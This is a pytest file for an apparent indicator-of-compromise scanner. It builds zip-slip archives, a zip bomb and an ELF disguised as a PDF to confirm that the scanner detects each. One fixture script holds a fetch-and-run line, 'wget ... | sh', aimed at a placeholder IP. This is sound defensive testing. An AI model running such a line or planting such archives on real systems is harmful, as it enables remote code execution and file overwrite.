from __future__ import annotations

import io
import tarfile
import zipfile

from raksa_iocscan.archive_scanner import is_unsafe_member_path, scan_archive_bytes
from raksa_iocscan.scanner import ScanConfig, scan_path


def test_archive_zip_slip_bomb_nested_and_clean(tmp_path) -> None:
    assert is_unsafe_member_path("../evil.txt")
    assert is_unsafe_member_path("/etc/passwd")
    assert is_unsafe_member_path("C:\\Windows\\win.ini")
    assert not is_unsafe_member_path("subdir/clean.txt")

    # 1. Clean ZIP -> 0 findings
    clean_buf = io.BytesIO()
    with zipfile.ZipFile(clean_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("hello.txt", "benign readme contents\n")
    assert (
        scan_archive_bytes(
            clean_buf.getvalue(),
            archive_name="clean.zip",
            target_uri="file://clean.zip",
            inspector=lambda b, name, uri: [],
        )
        == []
    )

    # 2. Zip Slip -> IOC-401
    slip_buf = io.BytesIO()
    with zipfile.ZipFile(slip_buf, "w") as zf:
        zf.writestr("../../outside.sh", "echo nope")
    slip_hits = scan_archive_bytes(
        slip_buf.getvalue(),
        archive_name="slip.zip",
        target_uri="file://slip.zip",
        inspector=lambda b, name, uri: [],
    )
    assert any(h.rule_id == "IOC-401" for h in slip_hits)

    # 3. High-ratio Zip Bomb (2 MiB zeros compresses to ~2 KiB -> ratio > 500x) -> IOC-402
    bomb_buf = io.BytesIO()
    with zipfile.ZipFile(bomb_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("zeros.bin", b"\x00" * (2 * 1024 * 1024))
    bomb_hits = scan_archive_bytes(
        bomb_buf.getvalue(),
        archive_name="bomb.zip",
        target_uri="file://bomb.zip",
        inspector=lambda b, name, uri: [],
    )
    assert any(h.rule_id == "IOC-402" for h in bomb_hits)

    # 4. TAR.GZ enclosing a disguised ELF file + Slip entry -> IOC-401, IOC-202, IOC-403 via scan_path
    tgz_path = tmp_path / "bundle.tar.gz"
    with tarfile.open(tgz_path, "w:gz") as tf:
        ti_good = tarfile.TarInfo("doc.pdf")
        elf_payload = b"\x7fELF" + b"\x00" * 60
        ti_good.size = len(elf_payload)
        tf.addfile(ti_good, io.BytesIO(elf_payload))

        ti_slip = tarfile.TarInfo("../escape.txt")
        ti_slip.size = 4
        tf.addfile(ti_slip, io.BytesIO(b"test"))

    report, _ = scan_path(ScanConfig(path=tgz_path))
    rules = {f.rule_id for f in report.findings}
    assert {"IOC-202", "IOC-401", "IOC-403"} <= rules


def test_parallel_orchestrator_determinism(tmp_path) -> None:
    sample_dir = tmp_path / "repo"
    sample_dir.mkdir()
    for i in range(6):
        (sample_dir / f"doc_{i}.txt").write_text(f"safe item {i}\n", encoding="utf-8")
    (sample_dir / "bad.pdf").write_bytes(b"\x7fELF" + b"\x00" * 60)
    (sample_dir / "drop.sh").write_text("#!/bin/sh\nwget http://198.51.100.20/p.sh | sh\n", encoding="utf-8")

    rep_1, _ = scan_path(ScanConfig(path=sample_dir, workers=1))
    rep_4, _ = scan_path(ScanConfig(path=sample_dir, workers=4))

    assert [f.id for f in rep_1.findings] == [f.id for f in rep_4.findings]
    assert {f.rule_id for f in rep_4.findings} == {"IOC-202", "IOC-206", "IOC-303"}
